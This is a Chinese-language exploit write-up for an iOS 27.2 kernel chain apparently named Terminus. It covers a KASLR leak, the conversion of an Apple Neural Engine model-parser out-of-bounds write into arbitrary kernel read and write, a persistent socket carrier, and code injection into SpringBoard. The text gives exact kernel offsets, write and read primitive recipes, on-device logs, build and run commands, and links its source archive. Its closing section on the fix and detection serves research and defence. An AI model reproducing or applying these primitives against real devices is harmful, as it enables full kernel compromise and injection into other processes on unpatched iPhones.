`kaslr_slide.c` 通过线程 park（阻塞在 pipe 读取，释放内核栈）和匿名内存 squeeze 制造 pageout/stack collection，扫描泄露页中的帧链（同页、16 字节对齐、递增的未签名 `x29` 链，至少 3 节），用保存的 `x30` 低 32 位对精确 kernelcache `__TEXT_EXEC` 中 715,022 个候选返回地址投票。

真机冷启动实际日志（完整记录见 `device_cold_run.log` ）：

```
[*] iOS 27.2 (24B119), uid 501
[*] kernel layout derived from the exact kernelcache
com.apple.kernel 080AA3DC-3398-33F9-BAAB-F900BF0D4D6C (kern.uuid),
715022 candidate return addresses
[1] LZFSE stream: one "bvxn" block for 698 bytes, last 22 bytes dropped -> 42 bytes
[*] memory: 3748 MB RAM, 2008 MB available to this app before jetsam
[*] squeeze: 1616 MB held, 384 MB target headroom, 390 MB available
[*] groom: 0.99s: 800 stacks parked for 15 ms, 1616 MB held
   6.9s  31863 reads  120707 pages  9 with a frame chain
          best 0x37bb8000, 37 votes to 9  (2 ticks, 2 parks)
[+] KASLR slide          0x37bb8000
    kernel load address  0xfffffff03ebc4000 (com.apple.kernel)
```

投票结果满足 Terminus 的阈值：至少 12 个不同返回地址、且最高票为第二名两倍（37 ≥ 2×9）。从文件集/内核符号推导出的静态 `com.apple.kernel` 基址为 `0xfffffff00700c000` ，加上 slide 后正好等于日志中的 `0xfffffff03ebc4000` 。

真机推导出的静态内核布局（来自设备 `Documents/krw-slide-cache.plist` ，sealed 到本次 boot）：

```
static_kernel_base       0xfffffff00700c000
image_size               0x3ff8000
slide                    0x37bb8000
runtime_base             0xfffffff03ebc4000
scratch_base             0xfffffff00adad000 (0x3000)
host_control             0xfffffff00ace00f0
host_data                0xfffffff00ad6d650 (0x1a0)
ack_control              0xfffffff00ace0118
ack_data                 0xfffffff00ad6d7f0
bulk_control             0xfffffff00ace01e0
bulk_data                0xfffffff00ad6d8ec
socket_pid_hash          0xfffffff00ada7058
socket_aperture_count    0xfffffff007c831b8
socket_aperture_table    0xfffffff007c831c0
socket_debug             0xfffffff00ad68038
read_low/high_plane      235 / 236
write_low/high_plane     91 / 92
```

* * *

## 5\. 从栈越界到内核读写原语

### 5.1 模板选择与目标几何

真机日志与 `krw-slide-cache.plist` 显示本次 24B119 的目标几何：

-   运行设备： `iPhone12,5 / 24B119` ；
-   ANE subtype： `3` ；
-   推导出的 read sink plane： `235/236` （legacy，native H12 read carrier）；
-   推导出的 write plane： `91/92` （legacy）；
-   `read_post_link = 0` ；
-   scratch： `0xfffffff00adad000` ，大小 `0x3000` 。

因此目标选择 `read_h12_template.hwx` 与 `zero_h12_template.hwx` 。所有内核地址均为未加 slide 的静态地址，运行时加 `0x37bb8000` 。

### 5.2 写原语：zero / max / exact

Terminus 在 `krw_ane_write.m` 中把越界写转化为三种 8 字节内核写：

1.  **零写** `zero64AtAddress`  
    计算 `encoded = address + 0x80` ，将低/高 32 位写入 zero 模板 `PlaneMap` 的 `+0x9c` 字段（文件偏移 `0x45f0` / `0x4724` ，即 plane 105/106），触发解析器栈帧越界，把后续解析流程引向目标地址并写入 0。源码同时验证 `address` 8 字节对齐、canonical，以及模型加载结果必须是允许的“写入后拒绝/完成”形状。
    
2.  **max 写** `write64MaxAtAddress`  
    加载 `write_max_template.hwx` ，patch 目标 map 的 plane 为推导出的 `91/92` ，patch `+0x9c` 为目标地址低/高 32 位，并把 value 字段低/高 32 位改为待写值。由于原语是单调 max 语义，目标已有值不大于新值时才得到期望结果； `UINT64_MAX` 可直接写入。
    
3.  **组合写** `composedWrite64AtAddress`  
    先 `zero64AtAddress(address)` ，再 `write64MaxAtAddress(address, value)` 。在目标地址先清零的窗口内， `max(0, value) = value` ，从而得到任意 64 位写。 `transientZeroWrite` 注释明确要求调用者在这两次模型加载之间保持目标不活跃。
    
4.  **exact 写** `write64ExactAtAddress`  
    对需要绕开 zero+max 窗口的目标，使用 `write_exact6_template.hwx` ，在 0x3000 字节 scratch 中伪造 context、procedure、descriptor、metadata、log vector 等对象，并通过 type-9 helper 的 `[value, value+1)` 区间检查执行精确存储。
    

公共 `krw_kwritebuf` 会先按 8 字节对齐读取原始 word，只合并调用者字节，逐个 word 执行 exact 写并读回验证；失败时逆序回滚并记录 rollback 结果。

### 5.3 读原语：重定向 host_statistics64 缓存

读原语不依赖解析器直接返回值，而是借用正常的内核 copyout 路径（ `krw_ane_read.m` ）：

1.  连续调用 16 次 `host_statistics64(HOST_VM_INFO64)` 超过内核对缓存请求的计数上限，使返回数据稳定来自静态缓存槽；
2.  用 max 写冻结 `hostVMInfo64ControlBase` 和 `+8` 的控制字；
3.  在 scratch 中伪造读取上下文： `envelope = target - 0x40` ，索引写 `aux` 、 `envelope` 与 scratch 链接字段；
4.  对 `read_h12_template.hwx` 的 4 个关键 map（plane 235/236/251/252）patch assignment 为：
    -   `relay` 低/高 32 位（ `relay = hostVMInfo64DataBase + slide` ）；
    -   `context` 低/高 32 位（ `context = scratchAddress` ）；
5.  加载模型后，解析器通过越界写把目标读取结果的低 32 位和高 32 位分别写到 `relay + 0x48` 与 `relay + 0x90` ；
6.  再调用 `host_statistics64(1)` 取回 relay，解码：

```c
value = ((uint64_t)KRWRead32(relayAfter, 0x90) << 32) |
        KRWRead32(relayAfter, 0x48);
```

7.  读操作会保存并恢复 relay 中可能被触碰的 6 个 8 字节槽（ `0, 0xa0, 0xa8, 0xc0, 0x48, 0x90` ），通过完整 0x1a0 字节比较确认恢复，再重置控制字段。

本机实际推导的读 relay 静态地址：

```
host_control = 0xfffffff00ace00f0
host_data    = 0xfffffff00ad6d650  (size 0x1a0)
```

### 5.4 持久化 socket carrier

初始化阶段用上述 ANE 原语读取当前进程、页表、物理 aperture 和 socket 对象，完成一次性安装：

1.  通过推导出的 `socketPIDHashDescriptor` （本机 `0xfffffff00ada7058` ）按 PID hash 查找到 app 的 `proc` ，再沿 `proc_ro -> task -> map -> pmap` 取得页表根；
2.  分配并 `mlock` 一个 16 KiB app 页，在页内 `+0x300` 写入标记 `"MBUFORIG"` （ `0x4d4255464f524947` ）；
3.  遍历三级页表并通过物理 aperture 表（ `0xfffffff007c831b8` 计数、 `0xfffffff007c831c0` 表）把该物理页翻译成内核虚拟别名，读回标记验证一致性；
4.  从 `proc + 0xf8` 文件表 → `fileproc + 0x10` → `fileglob + 0x38` 找到 Unix socket 对象；
5.  在 app 页 `+0x100` 构造 0x48 字节的合成 `mbuf` 头（ `data/length/type=1/flags=1/extentData/extentSize/...`）；
6.  用一次 ANE max 写修改 `socket + 0x90` （receive queue tail）指向 `pageAlias + 0x100` ，随后 `send` 安装 48 字节的队列字段；
7.  结束后等待 ANE transport 停止，所有后续读写只走 socket： `recv(MSG_PEEK)` 每次最多从目标内核地址拷贝 8 字节， `send` 利用 `[data+length, data+extentSize)` 写入目标地址；写入前回滚基线，写后读回验证；
8.  `krw_deinit` 通过发送 `-48` count 的 48 字节恢复 receive queue 的 6 个原始字，确认队列为空并校验 `SO_RCVBUF/SO_RCVLOWAT` 后，再关闭 fd、 `munlock` 、 `munmap` 。

Socket carrier 生命周期与读写时序：

```
The "iframe" tag is not supported by your browser.
```

* * *

## 6\. 真机验证

### 6.1 构建、安装与运行

使用 Xcode 27.2（iOS 27.2 SDK）构建并签名 Demo：

```bash
DEVELOPER_DIR=/Applications/Xcode.app/Contents/Developer \
xcodebuild -project demo/Demo.xcodeproj -scheme Demo \
  -configuration Debug -sdk iphoneos \
  -destination 'generic/platform=iOS' \
  -derivedDataPath .../DemoBuild \
  DEVELOPMENT_TEAM=<TEAM_ID> CODE_SIGN_STYLE=Automatic \
  -allowProvisioningUpdates build

xcrun devicectl device install app --device <UDID> .../Demo.app
```

设备信息（ `devicectl device info details` 与 `ideviceinfo` ）：

```
Product Type: iPhone12,5 (iPhone 11 Pro Max)
OS Version: 27.2
OS Build: 24B119
CPU: arm64e
Developer Mode Status: Enabled
```

设备侧通过 libgrabkernel2 下载 kernelcache 失败（首次因离线，随后 Apple CDN 的 Range 请求失败），因此把本机从 IPSW 提取的 `kernelcache.release.iphone12` 通过 `devicectl device copy to` 放入 Demo 容器：

```
Library/Caches/Kernelcaches/kernelcache.iPhone12,5-24B119.im4p
```

运行自测：

```bash
xcrun devicectl device process launch --device <UDID> --console \
  --terminate-existing com.forcequit.demo -- --krw-self-test
```

### 6.2 冷启动运行结果

关键日志（完整文件见 `device_cold_run.log` ）：

```python
18:51:05.638  KASLR cache miss
18:51:06.120  com.apple.kernel 080AA3DC-3398-33F9-BAAB-F900BF0D4D6C
18:51:06.120  715022 candidate return addresses
18:51:06.120  [1] LZFSE stream: one "bvxn" block for 698 bytes,
              last 22 bytes dropped -> 42 bytes
18:51:12.971  6.9s 31863 reads 120707 pages 9 with a frame chain
              best 0x37bb8000, 37 votes to 9 (2 ticks, 2 parks)
18:51:13.115  [+] KASLR slide 0x37bb8000
18:51:13.117      kernel load address 0xfffffff03ebc4000
18:51:13.176  KRW target derived: ANE subtype 3 (iPhone12,5/24B119)
18:51:13.180  KRW model templates verified
18:51:13.190  KRW ANE transport ready
18:51:27.199  KRW persistent carrier state ready
18:51:28.766  KRW carrier selected: socket
18:51:28.766  KRW ready: slide=0x0000000037bb8000 base=0xfffffff03ebc4000
18:51:28.766  KRW SELFTEST PASS va=39 tro=0x408 ast=0x424
              ctid=0x4d8 guard=0x5ec action=0x20 carrier=socket
18:51:28.767  KRW stopped
```

自测代码 `KRWSelfTestRun()` 执行的检查路径：

1.  `krw_init()` 返回 `KRWStatusOK` ；
2.  `krw_uses_socket_carrier()` 确认持久化 socket carrier 已激活；
3.  `krw_kreadbuf(info.kernelBase, &magic, 4)` 成功，且读到的 `magic == MH_MAGIC_64 (0xfeedfacf)` ；
4.  `RCDemoResolveTarget()` 成功，打印 `va=39 tro=0x408 ast=0x424 ctid=0x4d8 guard=0x5ec action=0x20` ；
5.  `krw_deinit()` 成功清理，进程退出码 `0` 。

这验证了 KASLR 推导、ANE 模型模板校验、内核读原语、socket carrier 和 RemoteCall 布局解析全链路均可在此真机/构建上工作。

### 6.3 缓存命中运行结果

不重启直接第二次运行：

```
18:51:32.936  KASLR and derived target cache accepted
18:51:32.938  KRW target derived: ANE subtype 3 (iPhone12,5/24B119)
18:51:32.942  KRW ANE transport ready
18:51:46.816  KRW persistent carrier state ready
18:51:48.324  KRW carrier selected: socket
18:51:48.324  KRW ready: slide=0x0000000037bb8000 base=0xfffffff03ebc4000
18:51:48.324  KRW SELFTEST PASS va=39 tro=0x408 ast=0x424
              ctid=0x4d8 guard=0x5ec action=0x20 carrier=socket
18:51:48.324  KRW stopped
```

两次运行得到完全一致的 slide (`0x37bb8000`)、runtime base (`0xfffffff03ebc4000`) 与布局字段；缓存版本省去了 KASLR 泄露阶段，总耗时由约 23.1 s 降至约 15.4 s，且退出后无 panic、无需重启即可再次建立 socket carrier。

### 6.4 静态/布局测试

使用 Xcode 27.2 的工具链运行仓库自带审计与布局测试：

```bash
PATH=/Applications/Xcode.app/Contents/Developer/Toolchains/XcodeDefault.xctoolchain/usr/bin:$PATH \
SDKROOT=/Applications/Xcode.app/Contents/Developer/Platforms/MacOSX.platform/Developer/SDKs/MacOSX.sdk \
python3 tests/audit_static.py
# RUNTIME LAYOUT PASS
# PASS

python3 demo/tests/audit_static.py
# PASS
```

* * *

## 7\. Demo 代码说明

`demo/` 是建立在 Terminus KRW 之上的 SpringBoard RemoteCall 演示工程（Bundle ID `com.forcequit.demo` ，Swift + Objective-C 混编， `SWIFT_OBJC_BRIDGING_HEADER = app/bridging_header.h` ）。它既提供完整的 RemoteCall 演示，也提供不修改 SpringBoard 状态的内核读写自测入口。

### 7.1 文件与模块职责

| 文件  | 行数/类型 | 职责  |
| --- | --- | --- |
| `demo/app/demo_app.swift` | Swift | `@main struct DemoApp: App` ，以 `NavigationStack { ContentView() }` 启动 |
| `demo/app/content_view.swift` | 115 行 Swift | UI 状态机、按钮、命令行参数分派（ `--krw-self-test` 、 `--rc-getpid-only` 、 `--auto-run` ）、完成后的 suspend/exit |
| `demo/app/bridging_header.h` | 27 行 C | 声明 `DemoPhase` 枚举和 3 个 C 入口： `RemoteCallRun` 、 `KRWSelfTestRun` 、 `RCGetPIDSelfTestRun` |
| `demo/app/demo_run.m` | 313 行 ObjC | 顶层流程编排：日志、Duo/Legacy 调度、自测与 RemoteCall 入口 |
| `demo/app/demo_target.m/.h` | 562/89 行 | 现场解析 `RCDemoLayout` ：PID hash、proc/task/thread/tro、IPC、进程名、shared cache slide |
| `demo/app/rc_compat.m/.h` | 147/30 行 | 为 legacy RemoteCall 代码提供 `kread*` 、SMR 指针、IPC 对象查询等兼容封装 |
| `demo/app/bulk_session_lease.m/.h` | 113/9 行 | 用 `Documents/bulk_session.open` 做 bulk ANE 会话租约，异常退出后强制要求重启 |
| `demo/app/remotecall.m/.h` | 1498 行 | **Legacy 39-bit RemoteCall 引擎**：异常端口、TRO dance、mutex wake、guard AST、远程调用、UIKit overlay |
| `demo/app/remotecall/duo_milestone.m/.h` | 3506 行 | **Duo 42-bit RemoteCall 引擎**：PAC 签名、协作 PAC 线程、TRO 栈签名、远程 dispatch/message、overlay |
| `demo/app/remotecall/duo_worker_io.m/.h` | 1352/95 行 | Duo controller 与同进程/签名 worker 之间的 localhost 认证 RPC，及 worker 侧 TRO 脚本 |
| `demo/app/remotecall/layout.h` | 18 行 | 将 `RCDemoLayout` 暴露为 `KRWDuoRemoteCallOffsets` 给 Duo 引擎使用 |
| `demo/app/info.plist` | plist | 开启 `UIFileSharingEnabled` 与 `LSSupportsOpeningDocumentsInPlace` ，便于取 `Documents/Demo.log` 与 `Documents/krw-slide-cache.plist` |
| `demo/app/revealer_squircle.png` / `Assets.xcassets` | 资源  | App 图标和 RemoteCall 注入 SpringBoard 的悬浮图 |

`demo/Demo.xcodeproj` 的 Sources 阶段同时编入 `demo/app/*` 、 `sources/krw/*` 、 `sources/kaslr/*` 、 `third_party/libgrabkernel2/*` 和 `third_party/partial/*` ； `kaslr_slide.c` 、 `leak.c` 、 `kernel_layout.c` 、 `grabkernel.m` 均在其中。

### 7.2 入口与命令行分派

`demo_app.swift` 只负责创建 `ContentView` 。 `content_view.swift` 在 `onAppear` 里检查 `CommandLine.arguments` ：

```swift
if CommandLine.arguments.contains("--krw-self-test") {
    phase = .kaslr
    UIApplication.shared.isIdleTimerDisabled = true
    KRWSelfTestRun { passed in
        DispatchQueue.main.async {
            UIApplication.shared.isIdleTimerDisabled = false
            phase = passed ? .done : .failed
            exit(passed ? 0 : 1)
        }
    }
    return
}
if CommandLine.arguments.contains("--rc-getpid-only") { ... RCGetPIDSelfTestRun ... }
if CommandLine.arguments.contains("--auto-run") {
    DispatchQueue.main.asyncAfter(deadline: .now() + 0.5) { run() }
}
```

手动点击按钮时调用 `run()` → `RemoteCallRun()` ； `Done` 后先 `perform("suspend")` 使 Demo 退到后台，再 `exit(0)` ，让注入到 SpringBoard 的 overlay 留在屏幕上。状态枚举 `DemoPhase` 与 C 侧 `bridging_header.h` 一一对应（0 idle / 1 KASLR / 2 exploit / 3 find / 4,7,8 remotecall 1/3..3/3 / 5 done / 6 failed）。

### 7.3 自测流程 KRWSelfTestRun

`KRWSelfTestRun` 位于 `demo_run.m:122` ，在后台队列执行完整初始化、校验、清理流程：

```
The "iframe" tag is not supported by your browser.
```

对应关键代码：

```objc
if (!krw_uses_socket_carrier()) { ... goto cleanup; }
if (krw_kreadbuf(info.kernelBase, &magic, sizeof(magic)) != KRWStatusOK ||
    magic != MH_MAGIC_64) { ... goto cleanup; }
if (!RCDemoResolveTarget(&layoutError) ||
    !(layout = RCDemoCurrentLayout())) { ... goto cleanup; }
DemoLog([NSString stringWithFormat:
    @"KRW SELFTEST PASS va=%u tro=%#x ast=%#x ctid=%#x guard=%#x action=%#x carrier=socket", ...]);
```

因此日志中 `KRW SELFTEST PASS` 等价于：KRW 初始化成功、socket carrier 激活、能够从运行时内核基址读到 `0xfeedfacf` 、且能基于实时内核对象解析出 RemoteCall 布局，最后 `krw_deinit` 清理成功。

### 7.4 RemoteCallRun 与 Duo / Legacy 分支

`RemoteCallRun` 位于 `demo_run.m:222` ，流程如下：

```
The "iframe" tag is not supported by your browser.
```

**设备分支判定**： `demo_target.m` 在 `RCResolveTaskAndThread` 末尾设置：

```c
layout->target = layout->kernel_va_bits == 42 ?
    RCDemoTargetDuo : RCDemoTargetLegacy;
```

本次 iPhone 11 Pro Max / iOS 27.2 日志为 `va=39` ，因此属于 **Legacy 39-bit** 分支。 `--krw-self-test` 日志打印的 `va=39` 与此一致。

### 7.5 Legacy RemoteCall 引擎（remotecall.m）

`RunLegacy` 先调用 `rc_compat_init()` 绑定实时布局，然后 `RCBulkSessionBegin()` 建立 bulk ANE 会话，再进入 `rc_run()` 。 `rc_run` 的 3 个阶段（通过 Swift `phase` 回调显示为 `remotecalling... (1/3)..(3/3)` ）：

1.  **阶段 0/1**： `rc_proc_by_name("SpringBoard")` 获取 `proc` ， `rc_task_threads2()` 取线程与 `TRO` ，验证 PID； `rc_session_start()` 创建异常端口、执行 TRO 安装（把 helper 线程停在 `thread_set_exception_ports_internal` 内），向目标注入 guard AST；远程调用 `malloc(0x400)` 、 `memset` ，用 `setjmp` 把字符串/路径/动画参数写进目标内存；通过 `objc_msgSend` 获取 `UIApplication.sharedApplication.windows.firstObject.windowScene` ，创建 `UIWindow` 并加入目标进程。
2.  **阶段 2**： `rc_session_stop` / `rc_session_resume` 让目标线程短暂回到 run loop（避免远程卡住触发 watchdog），再加载 `UIImage` 、创建 `UIImageView` 、设置动画 key/数值。
3.  **阶段 3**：配置 `CABasicAnimation` 、 `CAMediaTimingFunction` ，把 `position.x` 、 `position.y` 动画添加到 layer，最后 `setHidden:NO` 在同一事务中提交并显示 overlay。

清理时 `rc_run` 销毁异常端口并恢复线程； `RunLegacy` 调用 `RCBulkSessionEnd` 恢复 bulk 缓存和 ANE 状态。 `rc_compat.m` 将 `kreadbuf/kread64/kread32/kread_ptr/kread_smrptr/kvtophys` 等旧接口转到 `krw_kreadbuf` 和 `RCDemoResolveTaskForProc` ，因此 legacy 代码不需要硬编码内核偏移。

### 7.6 Duo 42-bit 引擎与 Worker IO（duo_milestone.m + duo_worker_io.m）

Duo 路径面向 42-bit（iPhone 18 Pro 等）设备：

-   `krw_duo_attach_worker_io()` 把 controller 与 `RCDuoWorkerIOServer()` 之间的 localhost 连接绑定给 `duo_milestone.m` ；
-   `RCDuoWorkerIOConnect` 使用端口 `47193` 、magic `0x44554f57494f3031` （ `"DUOWIO01"` ）和 16 字节 token 认证；本地模式由 `RCDuoWorkerIOPrepareLocalToken()` 生成；
-   `RCDuoWorkerIOTROBegin/Finish/Trigger/Restore` 通过固定、带 sequence 的帧协调 controller 与 worker 执行 TRO 替换；
-   `duo_milestone.m` 中 `RCPrepareCooperativePACSigner` / `RCExecuteCooperativePACSigner` 准备 PAC 签名线程， `RCDuoRemoteDispatch` 与 `RCDuoRemoteMessage` 完成远程函数调用和 ObjC 消息发送， `RCDuoRunOverlay` 创建与 legacy 类似的悬浮窗；
-   `krw_duo_remote_call` = `RCRunDuoRemoteCall(YES, ...)` ； `krw_duo_getpid` = `RCRunDuoRemoteCall(NO, ...)` ，后者只执行跨进程 `getpid` 并恢复目标线程，不创建 overlay；
-   结束前检查 `RCExceptionActionPortsAreClear` ，确认清理了异常 action 的端口引用；若 worker 状态不安全则置 `krw_duo_worker_io_quarantined()` ，Demo 跳过 `krw_deinit` 并提示重启。

### 7.7 实时布局解析 RCDemoResolveTarget

`demo_target.m` 不在代码里写死机型/build 偏移，而是在 `krw_init` 之后用内核读写现场解析：

-   `krw_pid_hash_descriptor()` 取得进程 PID hash 描述符地址， `RCPIDHash()` 使用与内核一致的 `0x7feb352d / 0x846ca68b` 混合，沿 bucket 链用 `link - 0xa0` 定位进程，并用 `proc_pid` 校验；
-   `RCResolveTaskAndThread()` 沿 `proc + 0x18 -> proc_ro + 0x8 -> task + 0x50 -> thread` 找到线程，在 `thread + 0x408..0x428` 扫描 `thread_t_tro` ，通过 `thread_ro` 的 owner/task/proc 反向关系证明唯一匹配（本次日志 `tro=0x408` ）；
-   `RCResolveIPC()` 解析 `task_itk_space + 0x48` 的 IPC 表、entry 和 port kobject，验证自持 task port 指回自身 task；
-   42-bit 路径额外用 `dlsym("getpid")` 读取 dyld shared cache slide，在 `task + 0x620..0x660` 中唯一匹配后写入 `task_shared_region_slide` ；
-   `RCDemoPIDForName()` 先用 `proc_listpids` / `proc_name` 搜索 SpringBoard，失败后在 PID 范围探测，最后才沿 `proc` 链表遍历并读取进程名字段；
-   从 `krw_remotecall_stack_layout()` 得到 `tro_lock_return` 、 `tro_spill_from_fp` （本次 `-72` ）、 `thread_mutex` (`0x430`)、 `thread_ctid` (`0x4d8`)、 `thread_ipc_active` (`0x423`)、 `thread_ast` (`0x424`)、 `task_exc_guard` (`0x5ec`)、 `exception_action_size` (`0x20`)。

这些值只对当前 process/boot 有效，因此 `RCDemoResolveTarget` 每次启动都重新验证；与 `krw-slide-cache.plist` 中记录的字段完全一致。

### 7.8 本次验证实际覆盖的 Demo 路径

本次真机执行的是 `--krw-self-test` ，覆盖：

-   `ContentView.onAppear` → `KRWSelfTestRun` 调度；
-   `krw_init` / KASLR / ANE 模板 / socket carrier；
-   `krw_kreadbuf` 读 `MH_MAGIC_64` ；
-   `RCDemoResolveTarget` （Legacy 39-bit，解析 `tro/ast/ctid/guard/action` ）；
-   `krw_deinit` 清理与进程退出码。

未执行会向 SpringBoard 注入悬浮窗的完整 `RemoteCallRun` / Duo `--rc-getpid-only` （后者要求 42-bit Duo 布局），以避免对测试设备桌面状态产生不必要的副作用。

* * *

## 8\. 修复与检测建议

-   公开说明指出 Apple 在 iOS 27.3 beta 1 (`24C5037i`) 中修复：在进入易受影响的代码前拒绝 plane ID > 3。本次对比 27.3 (`24C69`) 与 27.2 (`24B119`) 已确认，修复位于 `HandleOperationCommand` 的属性 `0x581` 分支：新增 `LSR X8, X23, #0x22; CBNZ X8, out-of-range` （伪代码 `if (v33 >> 34 != 0)` ）拒绝 `plane_value >= 4` ，打印 `"%s: plane id %u out of range"` 并返回状态 2； `populateBindIO` 消费端的无界索引逻辑在 27.3 中未改动，仍缺少 `<=3` 检查。
-   设备侧检测/取证可关注：
    1.  提取 `kernelcache` 并定位 `com.apple.driver.AppleH11ANEInterface` ，检查是否存在 `CMP W23, #0x581 -> STR W22, [X26,#0x84]` 以及 `populateBindIO` 中 `LDR W16,[X1,#0x84]; LSL #2; ADD base,W16,SXTW` 的无界索引序列；
    2.  检查应用容器/缓存中是否存在 `.hwx` 模板、 `Documents/lzfse_short_block.*` 、 `Documents/krw-slide-cache.plist` 、 `Documents/bulk_session.open` 、 `Library/Caches/Kernelcaches/kernelcache.*.im4p` ；
    3.  在受管设备上限制或审计对 `AppleNeuralEngine` 私有框架的模型加载行为，并尽快升级至已修复的 iOS 版本。
-   该利用依赖硬件 ANE subtype 和精确 kernelcache 几何，未知布局在加载第一个模型前 fail closed；但一旦命中，可获得完整内核读写并进一步构造 RemoteCall。

* * *

## 9\. 参考

-   Terminus 源码： `sources/kaslr/` 、 `sources/krw/` 、 `resources/*.hwx` 、 `tests/audit_static.py`
-   附录原始 KEXT： `analysis/iphone12,5_24b119/resources/`
-   Demo 源码： `resources/demo/` （完整 Demo 工程、 `app/` 源码、资源与 `tests/audit_static.py` ）

## 附件

- [resources.zip](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/attach/2026/12/35c940786d5411c6.zip) （1.77MB，0次下载）
